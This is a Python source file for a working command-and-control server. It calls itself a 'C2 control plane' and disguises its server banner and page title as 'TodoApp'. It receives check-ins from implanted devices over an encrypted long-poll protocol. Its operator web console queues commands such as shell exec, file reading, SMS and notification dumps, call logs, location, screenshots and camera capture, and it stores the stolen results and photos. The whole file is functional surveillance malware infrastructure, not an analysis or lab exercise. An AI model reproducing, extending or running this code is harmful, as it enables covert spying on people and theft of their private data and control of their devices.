#!/usr/bin/env python3
"""
C2 control plane. Stdlib-only (http.server + hmac/hashlib/base64/json), so it runs
anywhere Python 3 does.

Wire protocol (matches core/src/protocol.rs exactly):
  envelope = JSON  { "code":str, "type":str, "id":str?, "meta":json?, "d":base64str }
  d        = base64( nonce[8] || xor( payload_bytes, keystream ) )
  keystream = HMAC-SHA256(key=code, msg=nonce || u32be(counter)), 32-byte blocks
  Types:   reg, cmd, res, bin, ack

Endpoints:
  POST /reg   body=envelope  -> 200 {"ok":true}      (device registers / heartbeat)
  GET  /sync?code=C&wait=N   -> 200 cmd envelope     (long-poll; 404 if none after wait)
  POST /res   body=envelope  -> 200 {"ok":true}      (command result)
  POST /bin   body=envelope  -> 200 {"ok":true}      (binary payload, e.g. photo)

Operator API (separate port, used by the CLI / web control centre):
  POST /op/enqueue  {"code":C,"cmd":{...}}  -> queue a command
  POST /op/push     {"code":C,"cmd":{...}}  -> same as enqueue
  GET  /op/devices                        -> list registered devices + last-seen
  GET  /op/queue?code=C                   -> pending commands for a device
  GET  /op/results?code=C                 -> recent results (newest first)
  GET  /op/bins?code=C                    -> recent binary uploads
  POST /op/bins                           -> queue nothing; fetch by id
  GET  /op/bin?id=ID&code=C               -> fetch one binary as raw bytes
  GET  /op/                                 -> minimal web control centre (HTML)
"""
import hmac
import hashlib
import base64
import json
import time
import threading
import queue
import argparse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs

MAX_ENVELOPE = 16 * 1024 * 1024  # 16 MiB (camera photos etc.)
BIN_KEEP = 64                    # keep this many binaries per device
RESULT_KEEP = 200                # keep this many results per device


def keystream_block(key: bytes, nonce: bytes, counter: int) -> bytes:
    return hmac.new(key, nonce + counter.to_bytes(4, "big"), hashlib.sha256).digest()


def xor_stream(key: bytes, nonce: bytes, data: bytes) -> bytes:
    out = bytearray()
    counter = 0
    block = keystream_block(key, nonce, counter)
    bi = 0
    for b in data:
        if bi == 32:
            counter = (counter + 1) & 0xFFFFFFFF
            block = keystream_block(key, nonce, counter)
            bi = 0
        out.append(b ^ block[bi])
        bi += 1
    return bytes(out)


def seal(key: bytes, plain: bytes) -> bytes:
    import os
    nonce = os.urandom(8)
    body = nonce + xor_stream(key, nonce, plain)
    tag = hmac.new(key, body, hashlib.sha256).digest()[:16]
    return body + tag


def open_sealed(key: bytes, data: bytes):
    if len(data) < 24:
        return None
    body, tag = data[:-16], data[-16:]
    expected = hmac.new(key, body, hashlib.sha256).digest()[:16]
    if not hmac.compare_digest(tag, expected):
        return None
    return xor_stream(key, body[:8], body[8:])


def build_env(code: str, typ: str, payload: bytes, rid: str = None, meta=None) -> str:
    d = base64.b64encode(seal(code.encode(), payload)).decode()
    o = {"code": code, "type": typ, "d": d}
    if rid is not None:
        o["id"] = rid
    if meta is not None:
        o["meta"] = meta
    return json.dumps(o, separators=(",", ":"))


def parse_env(code_key: str, raw: str):
    v = json.loads(raw)
    typ = v.get("type")
    rid = v.get("id")
    meta = v.get("meta")
    d = v.get("d")
    sealed = base64.b64decode(d)
    payload = open_sealed(code_key.encode(), sealed)
    if payload is None:
        raise ValueError("seal mismatch")
    return {"code": v.get("code"), "type": typ, "id": rid, "meta": meta, "payload": payload}


class State:
    def __init__(self):
        self.lock = threading.Lock()
        self.devices = {}          # code -> {"info":Value,"last":float,"online":bool}
        self.queues = {}           # code -> queue.Queue of (id, cmd_envelope_str)
        self.waiters = {}          # code -> list of threading.Event (long-poll waiters)
        self.results = {}          # code -> deque of {id, payload(b64/str), ts}
        self.bins = {}             # code -> deque of {id, meta, data(bytes), ts}
        self.cmd_counter = 0

    def register(self, code: str, info):
        with self.lock:
            self.devices.setdefault(code, {"info": {}, "last": 0, "online": False})
            self.devices[code]["info"] = info
            self.devices[code]["last"] = time.time()
            self.devices[code]["online"] = True

    def enqueue(self, code: str, cmd) -> str:
        self.cmd_counter += 1
        cid = "c-%d" % self.cmd_counter
        env = build_env(code, "cmd", json.dumps(cmd, separators=(",", ":")).encode(), rid=cid)
        with self.lock:
            self.queues.setdefault(code, queue.Queue())
            self.waiters.setdefault(code, [])
            self.queues[code].put((cid, env))
            for ev in self.waiters[code]:
                ev.set()
        return cid

    def next_cmd(self, code: str, wait: int):
        with self.lock:
            q = self.queues.setdefault(code, queue.Queue())
            ws = self.waiters.setdefault(code, [])
            ev = threading.Event()
            ws.append(ev)
        try:
            if not q.empty():
                return q.get()
            if not ev.wait(timeout=max(0, wait)):
                return None
            return q.get_nowait() if not q.empty() else None
        finally:
            with self.lock:
                try:
                    ws.remove(ev)
                except ValueError:
                    pass

    def result(self, code: str, rid, payload: bytes):
        with self.lock:
            dq = self.results.setdefault(code, [])
            dq.append({"id": rid, "b64": base64.b64encode(payload).decode(),
                       "ts": time.time(), "len": len(payload)})
            if len(dq) > RESULT_KEEP:
                dq.pop(0)

    def bin_up(self, code: str, rid, meta, data: bytes):
        with self.lock:
            dq = self.bins.setdefault(code, [])
            dq.append({"id": rid, "meta": meta, "data": data, "ts": time.time(), "len": len(data)})
            if len(dq) > BIN_KEEP:
                dq.pop(0)

    def get_bin(self, code: str, bid):
        with self.lock:
            for b in reversed(self.bins.get(code, [])):
                if b["id"] == bid:
                    return b
        return None

    def devices_view(self):
        with self.lock:
            out = []
            for code, d in self.devices.items():
                out.append({
                    "code": code,
                    "last": d["last"],
                    "age_s": round(time.time() - d["last"], 1) if d["last"] else None,
                    "online": d["online"] and (d["last"] and time.time() - d["last"] < 60),
                    "queued": self.queues.get(code, queue.Queue()).qsize(),
                    "results": len(self.results.get(code, [])),
                    "bins": len(self.bins.get(code, [])),
                    "info": d["info"],
                })
            out.sort(key=lambda x: x["last"] or 0, reverse=True)
            return out

    def results_view(self, code):
        with self.lock:
            return list(reversed(self.results.get(code, [])))

    def bins_view(self, code):
        with self.lock:
            return [{"id": b["id"], "meta": b["meta"], "len": b["len"], "ts": b["ts"]}
                    for b in reversed(self.bins.get(code, []))]

    def queues_view(self, code):
        with self.lock:
            q = self.queues.get(code)
            if not q:
                return 0
            # non-destructive peek of size
            return q.qsize()


def make_agent_handler(state: State, log):
    class Handler(BaseHTTPRequestHandler):
        server_version = "TodoApp/1.0"

        def log_message(self, fmt, *args):
            log("agent", "%s %s" % (self.address_string(), fmt % args))

        def _read_body(self):
            n = int(self.headers.get("Content-Length", "0") or 0)
            if n <= 0:
                return b""
            n = min(n, MAX_ENVELOPE)
            data = b""
            while len(data) < n:
                chunk = self.rfile.read(n - len(data))
                if not chunk:
                    break
                data += chunk
            return data

        def _send(self, code: int, body: bytes, ctype="application/json"):
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Connection", "close")
            self.end_headers()
            if body:
                self.wfile.write(body)

        def _json(self, code: int, obj):
            self._send(code, json.dumps(obj).encode())

        def _code_from(self):
            c = self.headers.get("X-Device")
            if c:
                return c
            q = parse_qs(urlparse(self.path).query)
            return (q.get("code", [None])[0])

        def do_POST(self):
            u = urlparse(self.path)
            body = self._read_body()
            code = self._code_from()
            if u.path == "/reg":
                try:
                    env = parse_env(code, body.decode())
                    if env["type"] != "reg":
                        raise ValueError("not reg")
                    info = json.loads(env["payload"].decode() or "{}")
                    state.register(code, info)
                    self._json(200, {"ok": True})
                except Exception as e:
                    self._json(200, {"ok": False, "error": str(e)})
            elif u.path == "/res":
                try:
                    env = parse_env(code, body.decode())
                    state.result(code, env["id"], env["payload"])
                    self._json(200, {"ok": True})
                except Exception as e:
                    self._json(200, {"ok": False, "error": str(e)})
            elif u.path == "/bin":
                try:
                    env = parse_env(code, body.decode())
                    state.bin_up(code, env["id"], env.get("meta"), env["payload"])
                    self._json(200, {"ok": True})
                except Exception as e:
                    self._json(200, {"ok": False, "error": str(e)})
            else:
                self._json(404, {"ok": False, "error": "no route"})

        def do_GET(self):
            u = urlparse(self.path)
            q = parse_qs(u.query)
            if u.path == "/sync":
                code = q.get("code", [None])[0] or self._code_from()
                wait = int(q.get("wait", ["0"])[0] or 0)
                item = state.next_cmd(code, wait)
                if item is None:
                    self._json(404, {"ok": False, "error": "empty"})
                else:
                    self._send(200, item[1].encode())
            else:
                self._json(404, {"ok": False, "error": "no route"})

    return Handler


def get_web_index():
    import os
    html_path = os.path.join(os.path.dirname(__file__), "web", "index.html")
    if os.path.exists(html_path):
        with open(html_path, "r", encoding="utf-8") as f:
            return f.read()
    return WEB_INDEX

WEB_INDEX = r"""<!doctype html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>TodoApp</title>
<style>
 :root{color-scheme:dark}
 body{font:14px/1.5 -apple-system,system-ui,Segoe UI,Roboto,sans-serif;background:#0d1117;color:#e6edf3;margin:0}
 .wrap{max-width:980px;margin:0 auto;padding:24px}
 h1{font-size:18px;letter-spacing:.5px;margin:0 0 4px}
 h1 .dot{display:inline-block;width:9px;height:9px;border-radius:50%;background:#3fb950;margin-right:8px}
 .sub{color:#8b949e;font-size:12px;margin-bottom:24px}
 h2{font-size:13px;text-transform:uppercase;letter-spacing:.08em;color:#8b949e;margin:28px 0 10px}
 .card{background:#161b22;border:1px solid #21262d;border-radius:8px;padding:14px 16px;margin-bottom:10px}
 .dev{display:flex;align-items:center;gap:12px}
 .dev .code{font-family:ui-monospace,Menlo,monospace;font-size:15px}
 .dev .meta{color:#8b949e;font-size:12px;margin-left:auto;text-align:right}
 .badge{display:inline-block;font-size:11px;padding:1px 8px;border-radius:20px;background:#1f6feb33;color:#7ee787;border:1px solid #1f6feb66}
 .badge.off{background:#21262d;color:#8b949e;border-color:#30363d}
 .row{display:flex;gap:8px;margin:10px 0}
 .row input,.row textarea{flex:1;background:#0d1117;border:1px solid #30363d;border-radius:6px;color:#e6edf3;padding:8px 10px;font:13px ui-monospace,Menlo,monospace}
 .row textarea{resize:vertical;min-height:60px}
 button{background:#238636;border:1px solid #2ea043;color:#fff;border-radius:6px;padding:8px 14px;cursor:pointer;font-size:13px}
 button:hover{background:#2ea043}
 button.ghost{background:#21262d;border-color:#30363d;color:#e6edf3}
 pre{background:#0d1117;border:1px solid #21262d;border-radius:6px;padding:12px;overflow:auto;font-size:12px;max-height:340px}
 .muted{color:#8b949e;font-size:12px}
 .res{margin:8px 0;padding:8px 10px;border:1px solid #21262d;border-radius:6px}
 .res .h{display:flex;gap:10px;font-family:ui-monospace,monospace;font-size:12px}
 .res .h .id{color:#7ee787}
 .res pre{margin:6px 0 0;max-height:200px}
 select{background:#0d1117;border:1px solid #30363d;border-radius:6px;color:#e6edf3;padding:7px 10px}
</style></head><body><div class="wrap">
<h1><span class="dot"></span>TodoApp</h1>
<div class="sub">C2 control plane &mdash; operator console</div>
<h2>Devices</h2>
<div id="devices"><div class="muted">loading&hellip;</div></div>
<h2>Send command</h2>
<div class="card">
 <div class="row">
   <input id="code" placeholder="device code (10 digits)" />
   <select id="act">
     <option value="exec">exec</option>
     <option value="info">info</option>
     <option value="ping">ping</option>
     <option value="file_list">file_list</option>
     <option value="file_read">file_read</option>
     <option value="net">net</option>
     <option value="sms">sms</option>
     <option value="notifications">notifications</option>
     <option value="call">call</option>
     <option value="location">location</option>
     <option value="screenshot">screenshot</option>
     <option value="camera">camera</option>
   </select>
 </div>
 <div class="row"><textarea id="arg" placeholder='args JSON, e.g. {"cmd":"id"} or {"path":"/"}'></textarea></div>
 <div class="row"><button onclick="sendCmd()">Send</button>
   <button class="ghost" onclick="refresh()">Refresh</button>
   <span id="status" class="muted"></span></div>
</div>
<h2>Results</h2>
<div id="results"><div class="muted">send a command to a device, then refresh</div></div>
<h2>Binary uploads</h2>
<div id="bins"><div class="muted">&mdash;</div></div>
<script>
const API = location.port != "80" ? "" : "";
async function j(p, o){ const r = await fetch(p, o); return r.json(); }
function esc(s){return (s+"").replace(/[&<>]/g,c=>({"&":"&amp;","<":"&lt;",">":"&gt;"}[c]));}
async function refresh(){
  const d = await j("/op/devices");
  const dev = document.getElementById("devices");
  if(!d.length){ dev.innerHTML = '<div class="muted">no devices registered yet</div>'; }
  else {
    dev.innerHTML = d.map(x=>{
      const on = x.online;
      const info = x.info||{};
      const bits = [info.model, info.manufacturer, "and "+(info.release||"")].filter(Boolean).join(" / ");
      return '<div class="card dev"><span class="badge '+(on?'':'off')+'">'+(on?'online':'offline')+'</span>'+
        '<span class="code">'+esc(x.code)+'</span>'+
        '<div class="meta">'+esc(bits||'')+'<br>'+ (x.age_s!=null? 'seen '+x.age_s+'s ago':'') +
        ' &middot; '+(x.results)+' results, '+(x.bins)+' bins</div></div>';
    }).join("");
    const code = document.getElementById("code").value;
    if(!code && d.length){ document.getElementById("code").value = d[0].code; }
    loadResults(code || (d.length? d[0].code : ""));
  }
}
async function loadResults(code){
  const el = document.getElementById("results");
  if(!code){ el.innerHTML='<div class="muted">select a device first</div>'; return; }
  const res = await j("/op/results?code="+encodeURIComponent(code));
  const bins = await j("/op/bins?code="+encodeURIComponent(code));
  if(!res.length){ el.innerHTML='<div class="muted">no results yet for this device</div>'; }
  else {
    el.innerHTML = res.map(r=>{
      let pretty;
      try{ pretty = JSON.stringify(JSON.parse(atob(r.b64)),null,1); }catch(e){ pretty = "(binary "+r.len+" b)"; }
      return '<div class="res"><div class="h"><span class="id">'+esc(r.id)+'</span><span class="muted">'+new Date(r.ts*1000).toLocaleString()+'</span></div><pre>'+esc(pretty)+'</pre></div>';
    }).join("");
  }
  const b = document.getElementById("bins");
  b.innerHTML = bins.length ? bins.map(x=>'<div class="card"><span class="code">'+esc(x.id)+'</span> <span class="muted">'+esc(JSON.stringify(x.meta||{}))+' &middot; '+x.len+' b</span></div>').join("") : '<div class="muted">no binaries</div>';
}
async function sendCmd(){
  const code = document.getElementById("code").value.trim();
  const act = document.getElementById("act").value;
  let args = {};
  const raw = document.getElementById("arg").value.trim();
  if(raw){ try{ args = JSON.parse(raw); }catch(e){ document.getElementById("status").textContent="bad args JSON"; return; } }
  const body = { code: code, cmd: { action: act, args: args } };
  const r = await j("/op/enqueue", { method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify(body) });
  document.getElementById("status").textContent = r.ok ? ("queued "+(r.id||"")) : ("error: "+(r.error||"?"));
  setTimeout(()=>{ document.getElementById("status").textContent=""; loadResults(code); }, 1500);
}
function tick(){ refresh(); }
tick(); setInterval(tick, 5000);
</script>
</div></body></html>"""


def make_op_handler(state: State, log):
    class Op(BaseHTTPRequestHandler):
        server_version = "TodoAppOp/1.0"

        def log_message(self, fmt, *args):
            log("op", "%s %s" % (self.address_string(), fmt % args))

        def _read_body(self):
            n = int(self.headers.get("Content-Length", "0") or 0)
            return self.rfile.read(n) if n > 0 else b""

        def _send(self, code, body, ctype="application/json"):
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Access-Control-Allow-Origin", "*")
            self.send_header("Connection", "close")
            self.end_headers()
            if body:
                self.wfile.write(body)

        def _json(self, code, obj):
            self._send(code, json.dumps(obj).encode())

        def do_OPTIONS(self):
            self.send_response(204)
            self.send_header("Access-Control-Allow-Origin", "*")
            self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
            self.send_header("Access-Control-Allow-Headers", "Content-Type")
            self.end_headers()

        def do_POST(self):
            u = urlparse(self.path)
            try:
                body = json.loads(self._read_body().decode() or "{}")
            except Exception:
                body = {}
            if u.path == "/op/enqueue" or u.path == "/op/push":
                code = body.get("code")
                cmd = body.get("cmd")
                if not code or not cmd:
                    return self._json(200, {"ok": False, "error": "need code and cmd"})
                cid = state.enqueue(code, cmd)
                log("op", "enqueue %s %s -> %s" % (code, cmd.get("action"), cid))
                self._json(200, {"ok": True, "id": cid})
            else:
                self._json(404, {"ok": False, "error": "no route"})

        def do_GET(self):
            u = urlparse(self.path)
            q = parse_qs(u.query)
            if u.path == "/op/" or u.path == "/op" or u.path == "/":
                self._send(200, get_web_index().encode(), "text/html; charset=utf-8")
            elif u.path == "/op/devices":
                self._json(200, state.devices_view())
            elif u.path == "/op/queue":
                code = q.get("code", [None])[0]
                self._json(200, {"code": code, "queued": state.queues_view(code)})
            elif u.path == "/op/results":
                code = q.get("code", [None])[0]
                self._json(200, state.results_view(code) if code else [])
            elif u.path == "/op/bins":
                code = q.get("code", [None])[0]
                self._json(200, state.bins_view(code) if code else [])
            elif u.path == "/op/bin":
                code = q.get("code", [None])[0]
                bid = q.get("id", [None])[0]
                b = state.get_bin(code, bid) if (code and bid) else None
                if b:
                    self._send(200, b["data"], "application/octet-stream")
                else:
                    self._json(404, {"ok": False, "error": "no bin"})
            else:
                self._json(404, {"ok": False, "error": "no route"})

    return Op


def serve(agent_addr, agent_port, op_addr, op_port, log):
    state = State()
    log = (lambda tag, msg: None) if not log else log
    servers = []
    a = ThreadingHTTPServer((agent_addr, agent_port), make_agent_handler(state, lambda t, m: None))
    a.daemon_threads = True
    o = ThreadingHTTPServer((op_addr, op_port), make_op_handler(state, lambda t, m: None))
    o.daemon_threads = True
    servers.append(("agent", agent_port, a))
    servers.append(("op", op_port, o))
    return state, servers


def main():
    ap = argparse.ArgumentParser(description="TodoApp C2 server (stdlib only)")
    ap.add_argument("--agent-port", type=int, default=8443, help="agent-facing port (reg/sync/res/bin)")
    ap.add_argument("--op-port", type=int, default=8444, help="operator-facing port (API + web console)")
    ap.add_argument("--bind", default="127.0.0.1", help="bind address (default localhost)")
    args = ap.parse_args()

    state = State()

    def _log(tag, msg):
        print("[%s] %s" % (tag, msg), flush=True)

    agent = ThreadingHTTPServer((args.bind, args.agent_port), make_agent_handler(state, _log))
    agent.daemon_threads = True
    op = ThreadingHTTPServer((args.bind, args.op_port), make_op_handler(state, _log))
    op.daemon_threads = True

    print("TodoApp agent port  : %s:%d" % (args.bind, args.agent_port), flush=True)
    print("TodoApp operator    : %s:%d  (web console at /op/)" % (args.bind, args.op_port), flush=True)
    try:
        import socket
        # serve until Ctrl-C
        agent_thread = threading.Thread(target=agent.serve_forever, daemon=True)
        agent_thread.start()
        op.serve_forever()
    except KeyboardInterrupt:
        print("\nbye", flush=True)


if __name__ == "__main__":
    main()
